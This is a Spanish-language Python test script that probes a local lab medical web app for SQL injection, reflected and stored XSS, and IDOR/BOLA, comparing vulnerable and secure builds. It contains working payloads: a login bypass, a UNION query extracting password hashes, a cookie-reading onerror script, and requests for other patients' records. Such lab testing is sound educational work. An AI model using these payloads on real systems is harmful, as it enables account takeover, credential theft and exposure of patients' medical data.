"""
Pruebas manuales automatizadas de SQLi, XSS e IDOR/BOLA.
Se corre igual contra la app vulnerable y la segura para comparar.

Uso:
    python probar_vulnerabilidades.py http://127.0.0.1:5000   (vulnerable)
    python probar_vulnerabilidades.py http://127.0.0.1:5001   (segura)

Solo para la aplicacion de laboratorio local.
"""
import re
import sys

import requests

URL = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:5000").rstrip("/")
resultados = []


def titulo(t):
    print("\n" + "=" * 70 + f"\n{t}\n" + "=" * 70)


def csrf(s, ruta):
    """Obtiene el token CSRF si la pagina lo tiene (solo existe en la app segura)."""
    m = re.search(r'name="csrf" value="([^"]+)"', s.get(URL + ruta).text)
    return m.group(1) if m else ""


def login(usuario, password):
    s = requests.Session()
    token = csrf(s, "/login")
    r = s.post(URL + "/login", data={"usuario": usuario, "password": password, "csrf": token})
    return s, r


def veredicto(nombre, vulnerable, detalle):
    estado = "VULNERABLE" if vulnerable else "PROTEGIDO"
    resultados.append((nombre, estado))
    print(f"  -> Resultado: {estado}  ({detalle})")


# ---------------------------------------------------------------- SQL Injection
titulo("1. SQL INJECTION")

payload = "admin'-- "
print(f"[SQLi-1] POST /login  usuario={payload!r}  password='cualquiera'")
s, r = login(payload, "cualquiera")
entro = "Bienvenido" in r.text and "admin" in r.text
veredicto("SQLi-1 Bypass de login", entro,
          "entro como admin sin contrasena" if entro else f"login rechazado (HTTP {r.status_code})")

payload = "zzz' UNION SELECT usuario, password_hash FROM usuarios-- "
print(f"[SQLi-2] GET /medicos?q={payload}")
r = requests.get(URL + "/medicos", params={"q": payload})
hashes = re.findall(r"<td>([a-z.]+)</td><td>([0-9a-f]{64})</td>", r.text)
for u, h in hashes:
    print(f"     filtrado: {u:12s} {h[:24]}...")
veredicto("SQLi-2 Extraccion con UNION", bool(hashes),
          f"{len(hashes)} usuarios y hashes extraidos" if hashes else "no se filtraron datos")

# ---------------------------------------------------------------- XSS
titulo("2. CROSS-SITE SCRIPTING (XSS)")

payload = "<script>alert('XSS')</script>"
print(f"[XSS-1] Reflejado  GET /medicos?q={payload}")
r = requests.get(URL + "/medicos", params={"q": payload})
crudo = payload in r.text
print("     fragmento devuelto:", re.search(r"Resultados para: (.*?)</p>", r.text).group(1)[:80])
veredicto("XSS-1 Reflejado", crudo,
          "el <script> llega sin escapar al navegador" if crudo else "el contenido se devolvio escapado (&lt;script&gt;)")

payload = '<img src=x onerror="document.title=\'XSS:\'+document.cookie">'
print(f"[XSS-2] Almacenado  POST /mensajes  contenido={payload}")
s, _ = login("ana.torres", "Paciente1#Lab")
s.post(URL + "/mensajes", data={"contenido": payload, "csrf": csrf(s, "/mensajes")})
r = s.get(URL + "/mensajes")
crudo = payload in r.text
csp = r.headers.get("Content-Security-Policy", "(sin CSP)")
print(f"     Content-Security-Policy: {csp[:70]}")
veredicto("XSS-2 Almacenado", crudo,
          "el mensaje con JavaScript queda guardado y se ejecuta para todos" if crudo
          else "el mensaje se guarda como texto escapado y la CSP bloquea scripts")

# ---------------------------------------------------------------- IDOR / BOLA
titulo("3. CONTROL DE ACCESO ROTO (IDOR / BOLA)")
s, _ = login("ana.torres", "Paciente1#Lab")
print("Sesion iniciada como ana.torres (paciente_id = 1)")

r = s.get(URL + "/api/pacientes/1")
print(f"[Control] GET /api/pacientes/1 (su propio expediente) -> HTTP {r.status_code}")

for pid in (2, 3):
    r = s.get(URL + f"/expediente/{pid}")
    print(f"[IDOR] GET /expediente/{pid} -> HTTP {r.status_code}")
    m = re.search(r"<th>Diagnostico</th><td>(.*?)</td>", r.text)
    if m:
        print(f"     diagnostico ajeno visible: {m.group(1)}")
    veredicto(f"IDOR /expediente/{pid}", r.status_code == 200, f"HTTP {r.status_code}")

r = s.get(URL + "/api/pacientes/3")
print(f"[BOLA] GET /api/pacientes/3 -> HTTP {r.status_code}  {r.text.strip()[:90]}")
veredicto("BOLA /api/pacientes/3", r.status_code == 200, f"HTTP {r.status_code}")

# ---------------------------------------------------------------- resumen
titulo(f"RESUMEN  ({URL})")
for nombre, estado in resultados:
    print(f"  {nombre:32s} {estado}")
